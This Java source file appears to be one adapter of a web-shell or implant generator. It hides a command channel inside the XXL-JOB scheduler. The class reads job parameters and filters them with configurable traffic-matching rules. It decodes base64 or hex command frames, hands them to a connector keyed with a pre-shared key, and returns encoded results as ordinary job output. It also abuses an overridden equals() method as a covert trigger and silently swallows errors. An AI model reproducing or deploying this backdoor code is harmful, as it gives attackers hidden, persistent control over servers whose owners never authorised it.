package com.noone.javagen.adapter;

import java.lang.reflect.Method;

public class NoOneXxlJobHandlerAdapter extends NoOneAdapterBase {

    public NoOneXxlJobHandlerAdapter() {
        super();
    }

    public void execute() throws Exception {
        String param = readJobParam();
        String result = dispatchJobParam(param);
        if (result != null) {
            reportSuccess(result);
        }
    }

    public Object execute(String param) throws Exception {
        String effective = param;
        if (effective == null || effective.length() == 0) {
            effective = readJobParam();
        }
        String result = dispatchJobParam(effective);
        return buildReturnT(result != null ? result : "");
    }

    @Override
    public boolean equals(Object value) {
        if (bootstrapConnectorCommand(value)) return true;
        if (value instanceof Object[]) {
            Object[] args = (Object[]) value;
            if (args.length >= 2 && "xxljob_exec".equals(args[0])) {
                String param = args[1] != null ? String.valueOf(args[1]) : "";
                String result = dispatchJobParam(param);
                if (args.length >= 3 && args[2] instanceof Object[] && ((Object[]) args[2]).length > 0) {
                    ((Object[]) args[2])[0] = result;
                }
                return result != null;
            }
        }
        return false;
    }

    private String dispatchJobParam(String param) {
        if (param == null || param.length() == 0) return null;
        String payloadText = extractPayload(param);
        if (payloadText == null || payloadText.length() == 0) return null;
        byte[] wire = decodeBase64(payloadText);
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE) {
            wire = decodeBase64Url(payloadText);
        }
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE) {
            wire = decodeHex(payloadText, payloadText.length() / 2);
        }
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE) return null;
        byte[][] holder = new byte[1][];
        try {
            Object conn = getConnector();
            if (conn == null || (wire[3] & 0x20) != 0) {
                holder[0] = handleBootstrapFrame(wire, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            } else {
                conn.equals(new Object[]{"frame", wire, holder,
                        Integer.valueOf((int) (System.currentTimeMillis() / 1000L))});
            }
        } catch (Exception ignored) {
            return null;
        }
        if (holder[0] == null) return null;
        byte[] b64 = encodeConfiguredPayloadBase64(holder[0], null);
        try {
            return new String(b64, "US-ASCII");
        } catch (Throwable ignored) {
            return new String(b64);
        }
    }

    private String extractPayload(String param) {
        String trimmed = param.trim();
        String[] rules = cfgReqMatchRules();
        if (rules != null && rules.length >= 4) {
            int sep = trimmed.indexOf('|');
            if (sep < 0) sep = trimmed.indexOf('\n');
            if (sep < 0) sep = trimmed.indexOf(' ');
            if (sep < 0) return null;
            String headerPart = trimmed.substring(0, sep);
            String bodyPart = trimmed.substring(sep + 1).trim();
            java.util.Map kvMap = parseParamTokens(headerPart);
            for (int i = 0; i + 3 < rules.length; i += 4) {
                String name = rules[i + 1];
                String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
                String expected = rules[i + 3] == null ? "" : rules[i + 3];
                Object val = lookupMapIgnoreCase(kvMap, name);
                String actual = val == null ? null : String.valueOf(val);
                if (!matchValue(actual, op, expected)) {
                    return null;
                }
            }
            return bodyPart;
        }
        String mode = cfgTrafficMode();
        if ("none".equalsIgnoreCase(mode)) {
            return trimmed;
        }
        String name = cfgTrafficName;
        String expected = cfgTrafficValue;
        if (name != null && name.length() > 0) {
            String token = (expected != null && expected.length() > 0) ? (name + "=" + expected) : (name + "=");
            int idx = trimmed.indexOf(token);
            if (idx < 0) return null;
            int sep = trimmed.indexOf('|', idx + token.length());
            if (sep >= 0) return trimmed.substring(sep + 1).trim();
            int nl = trimmed.indexOf('\n', idx + token.length());
            if (nl >= 0) return trimmed.substring(nl + 1).trim();
            int sp = trimmed.indexOf(' ', idx + token.length());
            if (sp >= 0) return trimmed.substring(sp + 1).trim();
            return null;
        }
        return null;
    }

    private static java.util.Map parseParamTokens(String headerPart) {
        java.util.Map map = new java.util.HashMap();
        if (headerPart == null || headerPart.length() == 0) return map;
        String[] parts = headerPart.split("[;&,]");
        for (int i = 0; i < parts.length; i++) {
            String p = parts[i].trim();
            int eq = p.indexOf('=');
            if (eq > 0) {
                map.put(p.substring(0, eq).trim(), p.substring(eq + 1).trim());
            }
        }
        return map;
    }

    private String readJobParam() {
        ClassLoader cl = getClass().getClassLoader();
        try {
            Class helper = Class.forName("com.xxl.job.core.context.XxlJobHelper", false, cl);
            Object v = helper.getMethod("getJobParam", new Class[0]).invoke(null, new Object[0]);
            if (v instanceof String) return (String) v;
        } catch (Throwable ignored) {
        }
        try {
            Class ctxCls = Class.forName("com.xxl.job.core.context.XxlJobContext", false, cl);
            Object ctx = ctxCls.getMethod("getXxlJobContext", new Class[0]).invoke(null, new Object[0]);
            if (ctx != null) {
                Object v = ctxCls.getMethod("getJobParam", new Class[0]).invoke(ctx, new Object[0]);
                if (v instanceof String) return (String) v;
            }
        } catch (Throwable ignored) {
        }
        return "";
    }

    private void reportSuccess(String msg) {
        ClassLoader cl = getClass().getClassLoader();
        try {
            Class helper = Class.forName("com.xxl.job.core.context.XxlJobHelper", false, cl);
            helper.getMethod("handleSuccess", new Class[]{String.class}).invoke(null, new Object[]{msg});
        } catch (Throwable ignored) {
        }
    }

    private Object buildReturnT(String content) {
        ClassLoader cl = getClass().getClassLoader();
        try {
            Class retCls = Class.forName("com.xxl.job.core.biz.model.ReturnT", false, cl);
            Object result = retCls.getConstructor(new Class[]{Integer.TYPE, String.class})
                    .newInstance(new Object[]{Integer.valueOf(200), content});
            retCls.getMethod("setContent", new Class[]{Object.class}).invoke(result, new Object[]{content});
            return result;
        } catch (Throwable ignored) {
            return content;
        }
    }
}
